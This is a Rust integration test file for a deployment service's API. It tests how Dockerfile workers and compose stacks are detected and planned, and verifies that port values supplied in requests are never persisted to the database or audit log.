#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_dockerfile_with_no_expose_plans_a_worker_with_no_route() {
    let Some(app) = app().await else { return };
    let (mut alice, _) = owner(&app, "dfl-worker").await;
    let repo = format!(
        "worker-{}",
        ulid::Ulid::new().to_string().to_lowercase()[18..].to_owned()
    );
    let files = std::collections::BTreeMap::from([
        ("Dockerfile".to_owned(), WORKER_DOCKERFILE.to_owned()),
        (
            "worker.sh".to_owned(),
            "#!/bin/sh\nexec sleep 1\n".to_owned(),
        ),
    ]);
    ever_one_plugin_vcs_fake::scripted::FakeHost::new()
        .fake()
        .put_repo("fake-org", &repo, &files, Visibility::Public)
        .unwrap();
    let address = format!("fake:fake-org/{repo}");
    let (status, out) = detect(&mut alice, json!({ "repository": address })).await;
    assert_eq!(status, StatusCode::CREATED, "{out}");
    let detection = &out["detection"];
    assert_eq!(detection["kind"], "app", "{out}");
    assert_eq!(detection["builder"], "dockerfile", "{out}");
    assert_eq!(detection["port"], Value::Null, "no port: {out}");
    // Said where the settings show it.
    assert!(
        detection["findings"].as_array().is_some_and(|f| f
            .iter()
            .any(|f| f["code"] == "detect.no_port" && f["level"] == "warning")),
        "{out}"
    );
    let flow = out["flow"].as_str().unwrap();
    // Reached with no port given by hand: a target without public ingress (one that builds, so that
    // only the ingress could be lacking) lacks nothing for a worker.
    let (status, closed) = alice
        .call(
            Method::POST,
            "/v1/compute/targets",
            Some(json!({ "kind": "fake", "name": "dfl-worker-closed",
                         "config": { "capabilities": { "public_ingress": false,
                                                       "build": { "engine": "fake" } } } })),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{closed}");
    let closed = closed["id"].as_str().unwrap().to_owned();
    let (status, listed) = alice
        .call(
            Method::GET,
            &format!("/v1/deploy-flow/flows/{flow}/targets"),
            None,
        )
        .await;
    assert_eq!(status, StatusCode::OK, "{listed}");
    assert!(lacks_of(&listed, &closed).is_empty(), "{listed}");
    let spec_of = |planned: &Value| -> Value {
        planned["operations"]
            .as_array()
            .unwrap()
            .iter()
            .find(|o| o["op"] == "create_resource")
            .unwrap()["input"]["spec"]
            .clone()
    };
    // A place to run it, so that nothing but the port could block the plan.
    let (status, target) = alice
        .call(
            Method::POST,
            "/v1/compute/targets",
            Some(json!({ "kind": "fake", "name": "dfl-worker-target" })),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{target}");
    let target = target["id"].as_str().unwrap().to_owned();
    let planned = plan(&mut alice, json!({ "flow": flow, "target": target })).await;
    assert_eq!(planned["blocked"], false, "{planned}");
    let spec = spec_of(&planned);
    assert!(spec.get("routes").is_none(), "no route: {spec}");
    assert!(
        spec["processes"][0].get("ports").is_none(),
        "no port: {spec}"
    );
    // The control: a port given by hand plans the route on it.
    let ported = plan(
        &mut alice,
        json!({ "flow": flow, "target": target, "port": 9000 }),
    )
    .await;
    let spec = spec_of(&ported);
    assert_eq!(spec["processes"][0]["ports"][0]["port"], 9000, "{spec}");
    assert_eq!(spec["routes"][0]["port"], "http", "{spec}");
}

/// A worker image's Dockerfile: it runs a script and listens on nothing.
const WORKER_DOCKERFILE: &str =
    "FROM alpine:3.21\nCOPY worker.sh /worker.sh\nCMD [\"/worker.sh\"]\n";

// ── A stack's services, its primary, and the values its ports take ──────────────────────────

/// The value of a decoy name given beside a stack's port values: no `ports` entry takes it.
const DECOY_SENTINEL: &str = "EVER-SENTINEL-H62-decoy-5e1b";

/// A value given for a stack's port that is not a port.
const PORT_SENTINEL: &str = "EVER-SENTINEL-H62-port-7c40";

/// The literal the fixture's stack file writes for `web`'s `DATABASE_URL`.
const STACK_LITERAL: &str = "postgres://app:";

/// The detection `flow` keeps: the last one made for it.
async fn kept_detection(client: &mut Client, flow: &str) -> Value {
    let (status, kept) = client
        .call(Method::GET, &format!("/v1/deploy-flow/flows/{flow}"), None)
        .await;
    assert_eq!(status, StatusCode::OK, "{kept}");
    kept["detection"].clone()
}

/// The codes of `findings` that are a stack's (`stack.*`).
fn stack_codes(findings: &Value) -> Vec<String> {
    codes(findings)
        .into_iter()
        .filter(|c| c.starts_with("stack."))
        .collect()
}

/// `image` pinned by the digest the stacks' files and the corpus's stack write (a deploy runs an
/// image by digest only).
fn pinned(image: &str) -> String {
    format!("{image}@sha256:{}", "0123456789abcdef".repeat(4))
}

/// The input of the one `create_resource` `planned` has (a stack is one resource).
fn resource_of(planned: &Value) -> Value {
    let resources: Vec<&Value> = planned["operations"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|o| o["op"] == "create_resource")
        .collect();
    assert_eq!(resources.len(), 1, "{planned}");
    resources[0]["input"].clone()
}

/// Whether `planned` skips a stack (`stack_unavailable`, in an older plan).
fn skips_the_stack(planned: &Value) -> bool {
    planned["skipped"]
        .as_array()
        .unwrap()
        .iter()
        .any(|s| s["reason"] == "stack_unavailable")
}

/// Detect reads a stack's services and its primary with the values given for its `ports` entries
/// (`port_values`), and keeps none of them: the flow's stored input has no `port_values`; no table
/// (the flow's rows, the audit log, any other) holds a value given or a decoy name's value; and
/// neither the answers nor the flow's rows hold a literal of the stack file's `environment`, only
/// its names. A value that is not a port is named by its variable and its source, never shown.
/// Planning again without the values takes the file's default, never an earlier call's port. The
/// stack's `port` stays the golden's, and its `next_actions` ask `set_variable` only: its primary
/// leaves no port to pick. Its plan is one resource of kind `stack`, the one a detection without
/// the values plans (operations, skipped, hash): the values move the published port, never the
/// container port its route reaches. A port no service publishes blocks it.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_stacks_services_are_read_with_port_values_that_are_never_kept() {
    let Some(app) = app().await else { return };
    let pool = app.inspect();
    let (mut alice, ws) = owner(&app, "dfl-stack").await;
    let address = load("compose-stack", Visibility::Public);
    let golden: Value = serde_json::from_str(
        &std::fs::read_to_string(
            fixture_dir("compose-stack").join("../../expected/compose-stack.json"),
        )
        .unwrap(),
    )
    .unwrap();
    let web = |out: &Value| out["detection"]["services"][0].clone();

    // Without values, the file's default; with them, the port given, and the decoy dropped.
    let (status, plain) = detect(&mut alice, json!({ "repository": address })).await;
    assert_eq!(status, StatusCode::CREATED, "{plain}");
    let (status, given) = detect(
        &mut alice,
        json!({ "repository": address,
                "port_values": { "WEB_PORT": "9123", "DECOY": DECOY_SENTINEL } }),
    )
    .await;
    assert_eq!(status, StatusCode::CREATED, "{given}");
    for (out, published, source) in [(&plain, 8080, "default"), (&given, 9123, "given")] {
        let detection = &out["detection"];
        assert_eq!(detection["primary"], "web", "{out}");
        let names: Vec<&str> = detection["services"]
            .as_array()
            .unwrap()
            .iter()
            .map(|s| s["name"].as_str().unwrap())
            .collect();
        assert_eq!(names, ["web", "db"], "{out}");
        assert_eq!(web(out)["ports"][0]["published"], published, "{out}");
        assert_eq!(web(out)["ports"][0]["target"], 8080, "{out}");
        assert_eq!(
            web(out)["port_variables"],
            json!([{ "path": "services.web.ports.0", "variable": "WEB_PORT", "source": source }]),
            "{out}"
        );
        assert_eq!(web(out)["environment"], json!(["DATABASE_URL"]), "{out}");
        assert_eq!(
            stack_codes(&detection["findings"]),
            Vec::<String>::new(),
            "{out}"
        );
        // The golden's fields stay but `next_actions`: the stack's primary leaves no port to pick,
        // so the detector's `pick_port` goes, and nothing is listed apart.
        for field in ["kind", "builder", "port", "variables", "plan"] {
            assert_eq!(detection[field], golden[field], "{field}: {out}");
        }
        assert_eq!(golden["next_actions"], json!(["set_variable", "pick_port"]));
        assert_eq!(detection["next_actions"], json!(["set_variable"]), "{out}");
        assert!(detection.get("stack_next_actions").is_none(), "{out}");
        assert_eq!(detection["stack_file"], "compose.yaml", "{out}");
        // The stack file and the sample, read beside the detector's one read of the sample.
        assert_eq!(detection["read"]["files"], 3, "{out}");
    }

    // A value that is not a port: named by its variable and its source, never shown.
    let (status, wrong) = detect(
        &mut alice,
        json!({ "repository": address, "port_values": { "WEB_PORT": PORT_SENTINEL } }),
    )
    .await;
    assert_eq!(status, StatusCode::CREATED, "{wrong}");
    let unresolved: Vec<&Value> = wrong["detection"]["findings"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|f| f["code"] == "stack.port_unresolved")
        .collect();
    assert_eq!(unresolved.len(), 1, "{wrong}");
    assert_eq!(unresolved[0]["subject"], "services.web.ports.0", "{wrong}");
    // The stack's own port step.
    assert_eq!(unresolved[0]["next"], "set_port_values", "{wrong}");
    let fix = unresolved[0]["fix"].as_str().unwrap();
    assert!(fix.contains("`WEB_PORT` from the values given"), "{fix}");

    // Neither the answers nor the flows keep a value: the stored input has no `port_values`, and no
    // answer or flow has a key of that name. A finding's words may name the field (the stack's port
    // step asks for `port_values`), so the key is looked for as JSON writes it, quoted.
    let flows: Vec<String> = [&plain, &given, &wrong]
        .iter()
        .map(|out| out["flow"].as_str().unwrap().to_owned())
        .collect();
    for (out, flow) in [&plain, &given, &wrong].into_iter().zip(&flows) {
        let (status, kept) = alice
            .call(Method::GET, &format!("/v1/deploy-flow/flows/{flow}"), None)
            .await;
        assert_eq!(status, StatusCode::OK, "{kept}");
        assert!(kept["input"].get("port_values").is_none(), "{kept}");
        for text in [out.to_string(), kept.to_string()] {
            for needle in [
                DECOY_SENTINEL,
                PORT_SENTINEL,
                STACK_LITERAL,
                r#""port_values""#,
            ] {
                assert!(!text.contains(needle), "{needle}: {text}");
            }
        }
    }

    // The plan moves with none of it: with the values, it is the plan without them.
    let without = plan(&mut alice, json!({ "flow": flows[0] })).await;
    let with = plan(&mut alice, json!({ "flow": flows[1] })).await;
    for field in [
        "operations",
        "skipped",
        "plan_hash",
        "blocked",
        "next_actions",
    ] {
        assert_eq!(with[field], without[field], "{field}: {with} {without}");
    }
    // One resource of kind `stack`: `web` built, `db` running its image in full with its named
    // volume at 1024 MiB, a route to the primary's container port, the stack strategy with the
    // stack file, the Git source.
    assert!(!skips_the_stack(&with), "{with}");
    let resource = resource_of(&with);
    assert_eq!(resource["kind"], "stack", "{with}");
    let spec = &resource["spec"];
    assert_eq!(
        spec["processes"],
        json!([
            { "name": "web", "ports": [{ "name": "p8080", "port": 8080, "expose": "public" }],
              "depends_on": { "db": "started" } },
            { "name": "db", "image": pinned("docker.io/library/postgres"),
              "mounts": [{ "volume": "db-data", "path": "/var/lib/postgresql/data" }] }
        ]),
        "{with}"
    );
    assert_eq!(
        spec["volumes"],
        json!([{ "name": "db-data", "kind": "named", "size_mib": 1024 }]),
        "{with}"
    );
    assert_eq!(
        spec["routes"],
        json!([{ "name": "web", "process": "web", "port": "p8080" }]),
        "{with}"
    );
    assert_eq!(
        spec["build"],
        json!({ "strategy": "stack", "compose_file": "compose.yaml" }),
        "{with}"
    );
    assert_eq!(spec["source"]["kind"], "git", "{with}");
    // What the plan leaves to the person, said: the volume's size, the `environment` name no
    // variable gives (`POSTGRES_PASSWORD` is a detected variable), by name only, and the services
    // that set no `restart`.
    assert_eq!(
        stack_codes(&with["findings"]),
        [
            "stack.volume_size",
            "stack.environment",
            "stack.restart_default"
        ],
        "{with}"
    );
    let environment = with["findings"]
        .as_array()
        .unwrap()
        .iter()
        .find(|f| f["code"] == "stack.environment")
        .unwrap();
    assert_eq!(environment["next"], "set_variable", "{environment}");
    let fix = environment["fix"].as_str().unwrap();
    assert!(
        fix.contains("DATABASE_URL") && !fix.contains("POSTGRES_PASSWORD"),
        "{fix}"
    );

    // Planning again (a port asked for detects again) without the values takes the file's
    // default, never the earlier call's 9123: the detection the plan made is the flow's.
    let again = plan(&mut alice, json!({ "flow": flows[1], "port": 8080 })).await;
    let detection = kept_detection(&mut alice, &flows[1]).await;
    let services = &detection["services"];
    assert_eq!(services[0]["ports"][0]["published"], 8080, "{detection}");
    assert_eq!(
        services[0]["port_variables"][0]["source"], "default",
        "{detection}"
    );
    assert_eq!(detection["primary"], "web", "{detection}");
    assert_eq!(stack_codes(&detection["findings"]), Vec::<String>::new());
    // With 8080 asked, the route is `web`'s 8080, and no port is left to pick.
    assert_eq!(
        resource_of(&again)["spec"]["routes"],
        json!([{ "name": "web", "process": "web", "port": "p8080" }]),
        "{again}"
    );
    assert!(
        !again["next_actions"]
            .as_array()
            .unwrap()
            .contains(&json!("pick_port")),
        "{again}"
    );
    // The control: 9123 asked for again, with no values, is a port no service publishes. The
    // detection says so, and the plan does too: it is blocked, asks for a port, and routes nothing.
    let other = plan(&mut alice, json!({ "flow": flows[1], "port": 9123 })).await;
    let detection = kept_detection(&mut alice, &flows[1]).await;
    assert_eq!(
        stack_codes(&detection["findings"]),
        ["stack.port_not_published"],
        "{detection}"
    );
    assert!(
        stack_codes(&other["findings"]).contains(&"stack.port_not_published".to_owned()),
        "{other}"
    );
    assert_eq!(other["blocked"], true, "{other}");
    assert!(
        other["next_actions"]
            .as_array()
            .unwrap()
            .contains(&json!("pick_port")),
        "{other}"
    );
    assert!(
        resource_of(&other)["spec"].get("routes").is_none(),
        "{other}"
    );
    assert_ne!(other["plan_hash"], again["plan_hash"], "{other}");

    // Stored nowhere: no table holds a value given or the decoy's; the flows' rows and the
    // workspace's audit rows hold no literal of the stack file and no key `port_values`, and name
    // its variables (the control). A flow's detection keeps the stack's findings, whose words may
    // name the field, so the key is looked for as JSON writes it, quoted, as above.
    for needle in [DECOY_SENTINEL, PORT_SENTINEL] {
        let held = holding(pool, needle).await;
        assert!(held.is_empty(), "{needle} is held: {held:?}");
    }
    let rows: Vec<String> = sqlx::query_scalar(
        "SELECT row_to_json(f)::text FROM p_deploy_flow.flows f WHERE id = ANY($1)
         UNION ALL SELECT row_to_json(a)::text FROM one_audit a WHERE workspace_id = $2",
    )
    .bind(&flows)
    .bind(ws.to_string())
    .fetch_all(pool)
    .await
    .unwrap();
    assert!(
        rows.len() >= flows.len() * 2,
        "the flows and their audit rows: {rows:?}"
    );
    let rows = rows.join("\n");
    for needle in [STACK_LITERAL, r#""port_values""#] {
        assert!(!rows.contains(needle), "{needle}: {rows}");
    }
    assert!(rows.contains("DATABASE_URL"), "the control: {rows}");
}

/// A stack whose two services both publish a port, each image pinned by digest, as a deploy runs
/// it.
const TWO_PUBLISHED: &str = "services:
  web:
    image: example.com/web@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef
    ports: [\"8080:8080\"]
  admin:
    image: example.com/admin@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef
    ports: [\"9000:9000\"]
";

/// A stack whose two services both publish a port, with no `port` given, keeps `stack.no_primary`
/// (a blocker, `pick_port`) in its detection, and its plan, which plans the stack, takes it:
/// blocked, asking `pick_port`, with no route, each published port said. With a port chosen, the
/// stack is one resource of kind `stack` routed to the service that publishes it, the other's port
/// said and not routed, and `ready`; created, the flow makes that resource and deploys it.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_stack_whose_two_services_publish_is_planned_once_a_port_is_chosen() {
    let Some(app) = app().await else { return };
    let (mut alice, _) = owner(&app, "dfl-stack-two").await;
    let target = target_of(&mut alice, "dfl-stack-two").await;
    let repo = format!(
        "stack-two-{}",
        ulid::Ulid::new().to_string().to_lowercase()[18..].to_owned()
    );
    let files =
        std::collections::BTreeMap::from([("compose.yaml".to_owned(), TWO_PUBLISHED.to_owned())]);
    ever_one_plugin_vcs_fake::scripted::FakeHost::new()
        .fake()
        .put_repo("fake-org", &repo, &files, Visibility::Public)
        .unwrap();
    let address = format!("fake:fake-org/{repo}");
    let (status, out) = detect(
        &mut alice,
        json!({ "repository": address, "target": target }),
    )
    .await;
    assert_eq!(status, StatusCode::CREATED, "{out}");
    let detection = &out["detection"];
    assert_eq!(detection["kind"], "stack", "{out}");
    assert_eq!(detection["primary"], Value::Null, "{out}");
    let no_primary: Vec<&Value> = detection["findings"]
        .as_array()
        .unwrap()
        .iter()
        .filter(|f| f["code"] == "stack.no_primary")
        .collect();
    assert_eq!(no_primary.len(), 1, "{out}");
    assert_eq!(no_primary[0]["level"], "blocker", "{out}");
    assert_eq!(no_primary[0]["next"], "pick_port", "{out}");
    let flow = out["flow"].as_str().unwrap().to_owned();

    let unchosen = plan(&mut alice, json!({ "flow": flow })).await;
    assert_eq!(
        stack_codes(&unchosen["findings"]),
        [
            "stack.no_primary",
            "stack.port_not_routed",
            "stack.restart_default"
        ],
        "{unchosen}"
    );
    assert_eq!(unchosen["blocked"], true, "{unchosen}");
    assert_eq!(unchosen["next_actions"], json!(["pick_port"]), "{unchosen}");
    assert!(!skips_the_stack(&unchosen), "{unchosen}");
    assert!(
        resource_of(&unchosen)["spec"].get("routes").is_none(),
        "{unchosen}"
    );
    assert!(
        out["detection"].get("stack_next_actions").is_none(),
        "{out}"
    );
    // With a port chosen: the detection has its primary and no `stack.*` finding, and the plan
    // routes it.
    let chosen = plan(&mut alice, json!({ "flow": flow, "port": 8080 })).await;
    let detection = kept_detection(&mut alice, &flow).await;
    assert_eq!(detection["primary"], "web", "{detection}");
    assert_eq!(stack_codes(&detection["findings"]), Vec::<String>::new());
    assert_eq!(
        stack_codes(&chosen["findings"]),
        ["stack.port_not_routed", "stack.restart_default"],
        "{chosen}"
    );
    assert_eq!(chosen["blocked"], false, "{chosen}");
    assert_eq!(chosen["next_actions"], json!(["ready"]), "{chosen}");
    let resource = resource_of(&chosen);
    assert_eq!(resource["kind"], "stack", "{chosen}");
    assert_eq!(
        resource["spec"]["processes"],
        json!([
            { "name": "web", "image": pinned("example.com/web"),
              "ports": [{ "name": "p8080", "port": 8080, "expose": "public" }] },
            { "name": "admin", "image": pinned("example.com/admin"),
              "ports": [{ "name": "p9000", "port": 9000, "expose": "internal" }] }
        ]),
        "{chosen}"
    );
    assert_eq!(
        resource["spec"]["routes"],
        json!([{ "name": "web", "process": "web", "port": "p8080" }]),
        "{chosen}"
    );
    assert_eq!(
        resource["spec"]["build"],
        json!({ "strategy": "stack", "compose_file": "compose.yaml" }),
        "{chosen}"
    );

    // Created: the flow makes the one resource of kind `stack` and deploys it.
    let (status, started) = create(
        &mut alice,
        json!({ "flow": flow, "plan_hash": chosen["plan_hash"] }),
        None,
    )
    .await;
    assert_eq!(status, StatusCode::ACCEPTED, "{started}");
    let ended = settle_flow(&app, &mut alice, &flow).await;
    assert_eq!(ended["status"], "succeeded", "{ended}");
    let made = step_of(&ended, "create_resource");
    assert_eq!(made["state"], "done", "{ended}");
    let id = made["object"].as_str().unwrap();
    let (status, got) = alice
        .call(Method::GET, &format!("/v1/resources/{id}"), None)
        .await;
    assert_eq!(status, StatusCode::OK, "{got}");
    assert_eq!(got["kind"], "stack", "{got}");
    assert_eq!(got["spec"]["routes"][0]["process"], "web", "{got}");
    assert_eq!(got["spec"]["build"]["strategy"], "stack", "{got}");
}

/// A stack whose services pull their images by tag: `web` from a host a test registry takes, `db`
/// from `docker.io`.
const TWO_TAGGED: &str = "services:
  web:
    image: registry.dfl.test/acme/web:1.4
    ports: [\"8080:8080\"]
    restart: always
  db:
    image: postgres:17
    restart: always
";

/// The plan asks the workspace, through the registry plugin, which hosts of a stack's tags it has a
/// registry connection for, since the stack build pins a tag through that registry only. Before the
/// workspace has one for `registry.dfl.test`, both tags block at their image, each fix naming its
/// host; with it, `web`'s tag is planned as written and the tag of `docker.io` still blocks.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_stacks_tag_is_planned_once_the_workspace_has_a_registry_for_its_host() {
    let Some(app) = app().await else { return };
    let (mut alice, _) = owner(&app, "dfl-stack-tag").await;
    let target = target_of(&mut alice, "dfl-stack-tag").await;
    let repo = format!(
        "stack-tag-{}",
        ulid::Ulid::new().to_string().to_lowercase()[18..].to_owned()
    );
    let files =
        std::collections::BTreeMap::from([("compose.yaml".to_owned(), TWO_TAGGED.to_owned())]);
    ever_one_plugin_vcs_fake::scripted::FakeHost::new()
        .fake()
        .put_repo("fake-org", &repo, &files, Visibility::Public)
        .unwrap();
    let address = format!("fake:fake-org/{repo}");
    let (status, out) = detect(
        &mut alice,
        json!({ "repository": address, "target": target }),
    )
    .await;
    assert_eq!(status, StatusCode::CREATED, "{out}");
    assert_eq!(out["detection"]["kind"], "stack", "{out}");
    let flow = out["flow"].as_str().unwrap().to_owned();
    // The blockers of an image run by tag, as `(subject, fix)` by subject.
    let not_pinned = |planned: &Value| -> Vec<(String, String)> {
        let mut found: Vec<(String, String)> = planned["findings"]
            .as_array()
            .unwrap()
            .iter()
            .filter(|f| f["code"] == "stack.image_not_digest")
            .map(|f| {
                (
                    f["subject"].as_str().unwrap().to_owned(),
                    f["fix"].as_str().unwrap().to_owned(),
                )
            })
            .collect();
        found.sort();
        found
    };

    let before = plan(&mut alice, json!({ "flow": flow })).await;
    let blocked = not_pinned(&before);
    assert_eq!(
        blocked.iter().map(|b| b.0.as_str()).collect::<Vec<_>>(),
        ["services.db.image", "services.web.image"],
        "{before}"
    );
    assert!(blocked[0].1.contains("`docker.io`"), "{}", blocked[0].1);
    assert!(
        blocked[1].1.contains("`registry.dfl.test`"),
        "{}",
        blocked[1].1
    );
    assert_eq!(before["blocked"], true, "{before}");

    let (status, reg) = alice
        .call(
            Method::POST,
            "/v1/registry/registries",
            Some(
                json!({ "name": "Pulls", "provider": "oci", "flavour": "generic",
                         "endpoint": "registry.dfl.test" }),
            ),
        )
        .await;
    assert_eq!(status, StatusCode::CREATED, "{reg}");
    let after = plan(&mut alice, json!({ "flow": flow })).await;
    let blocked = not_pinned(&after);
    assert_eq!(
        blocked.iter().map(|b| b.0.as_str()).collect::<Vec<_>>(),
        ["services.db.image"],
        "{after}"
    );
    assert!(blocked[0].1.contains("`docker.io`"), "{}", blocked[0].1);
    assert_eq!(
        resource_of(&after)["spec"]["processes"][0]["image"],
        "registry.dfl.test/acme/web:1.4",
        "{after}"
    );
}

/// A stack whose `web` publishes the port its variable gives, each image pinned by digest.
const ONE_VARIABLE: &str = "services:
  web:
    image: example.com/web@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef
    ports: [\"${WEB_PORT:-8080}:8080\"]
  db:
    image: example.com/db@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef
";

/// A decoy name's value given beside a stack's port values in a plan and a create.
const S7_DECOY: &str = "EVER-SENTINEL-H62-decoy-s7-91d2";

/// Another decoy value, given with the same idempotency key.
const S7_DECOY_AGAIN: &str = "EVER-SENTINEL-H62-decoy-s7-again-3a77";

/// A stack's `port_values` reach a plan of its flow (an override: `merged_input`, then a detection
/// again with them) and a create with an idempotency key, and none is kept: no table of any schema
/// holds a value given or a decoy's, and the flow's row and the workspace's audit rows have no
/// `port_values`. The create's request hash counts them by name only: the same key with other
/// values answers the same flow, and with other names is another request. A plan with `port_values:
/// null` and `port: null` (what MCP clients send for what they leave out) overrides nothing and
/// detects nothing again: the flow keeps the port the values gave.
#[tokio::test(flavor = "multi_thread", worker_threads = 2)]
async fn a_stacks_port_values_reach_a_plan_and_a_create_and_are_kept_nowhere() {
    let Some(app) = app().await else { return };
    let pool = app.inspect();
    let (mut alice, ws) = owner(&app, "dfl-stack-s7").await;
    let target = target_of(&mut alice, "dfl-stack-s7").await;
    let repo = format!(
        "stack-s7-{}",
        ulid::Ulid::new().to_string().to_lowercase()[18..].to_owned()
    );
    let files =
        std::collections::BTreeMap::from([("compose.yaml".to_owned(), ONE_VARIABLE.to_owned())]);
    ever_one_plugin_vcs_fake::scripted::FakeHost::new()
        .fake()
        .put_repo("fake-org", &repo, &files, Visibility::Public)
        .unwrap();
    let address = format!("fake:fake-org/{repo}");
    let published = |detection: &Value| detection["services"][0]["ports"][0]["published"].clone();
    let (status, out) = detect(
        &mut alice,
        json!({ "repository": address, "target": target }),
    )
    .await;
    assert_eq!(status, StatusCode::CREATED, "{out}");
    assert_eq!(published(&out["detection"]), 8080, "{out}");
    let flow = out["flow"].as_str().unwrap().to_owned();

    // Through a plan of the flow: an override, so it detects again with them; the decoy dropped.
    let planned = plan(
        &mut alice,
        json!({ "flow": flow, "port_values": { "WEB_PORT": "9123", "DECOY": S7_DECOY } }),
    )
    .await;
    assert_eq!(planned["blocked"], false, "{planned}");
    let detection = kept_detection(&mut alice, &flow).await;
    assert_eq!(published(&detection), 9123, "{detection}");
    assert_eq!(
        detection["services"][0]["port_variables"][0]["source"], "given",
        "{detection}"
    );
    let hash = planned["plan_hash"].as_str().unwrap().to_owned();

    // `null`, as MCP clients send it: no override, so no detection again, which would have taken
    // the file's default (the values are never kept).
    let nulls = plan(
        &mut alice,
        json!({ "flow": flow, "port_values": null, "port": null }),
    )
    .await;
    assert_eq!(nulls["plan_hash"], hash.as_str(), "{nulls}");
    assert_eq!(
        published(&kept_detection(&mut alice, &flow).await),
        9123,
        "a field set to null detected again"
    );

    // Through a create with an idempotency key; the same key with other values is the same
    // request, and with other names another one.
    let body = |values: Value| json!({ "flow": flow, "plan_hash": hash, "port_values": values });
    let (status, started) = create(
        &mut alice,
        body(json!({ "WEB_PORT": "9123", "DECOY": S7_DECOY })),
        Some("s7-key"),
    )
    .await;
    assert_eq!(status, StatusCode::ACCEPTED, "{started}");
    assert_eq!(started["flow"], flow.as_str(), "{started}");
    let (status, again) = create(
        &mut alice,
        body(json!({ "WEB_PORT": "9124", "DECOY": S7_DECOY_AGAIN })),
        Some("s7-key"),
    )
    .await;
    assert_eq!(status, StatusCode::ACCEPTED, "{again}");
    assert_eq!(again["flow"], flow.as_str(), "one key, one flow: {again}");
    let (status, other) = create(
        &mut alice,
        body(json!({ "ADMIN_PORT": "9123" })),
        Some("s7-key"),
    )
    .await;
    assert_eq!(status, StatusCode::CONFLICT, "{other}");
    assert_eq!(other["reason"], "idempotency_mismatch", "{other}");
    let ended = settle_flow(&app, &mut alice, &flow).await;
    assert!(
        matches!(ended["status"].as_str(), Some("succeeded" | "failed")),
        "{ended}"
    );

    // Kept nowhere: the key's hash is kept (the control), no value given nor the decoys'.
    let keys: i64 = sqlx::query_scalar(
        "SELECT count(*) FROM p_deploy_flow.idempotency_keys WHERE flow_id = $1",
    )
    .bind(&flow)
    .fetch_one(pool)
    .await
    .unwrap();
    assert_eq!(keys, 1, "the key is kept");
    for needle in [S7_DECOY, S7_DECOY_AGAIN] {
        let held = holding(pool, needle).await;
        assert!(held.is_empty(), "{needle} is held: {held:?}");
    }
    let rows: Vec<String> = sqlx::query_scalar(
        "SELECT row_to_json(f)::text FROM p_deploy_flow.flows f WHERE id = $1
         UNION ALL SELECT row_to_json(a)::text FROM one_audit a WHERE workspace_id = $2",
    )
    .bind(&flow)
    .bind(ws.to_string())
    .fetch_all(pool)
    .await
    .unwrap();
    assert!(rows.len() >= 2, "the flow and its audit rows: {rows:?}");
    let rows = rows.join("\n");
    assert!(!rows.contains("port_values"), "{rows}");
    assert!(rows.contains("WEB_PORT"), "the control: {rows}");
}
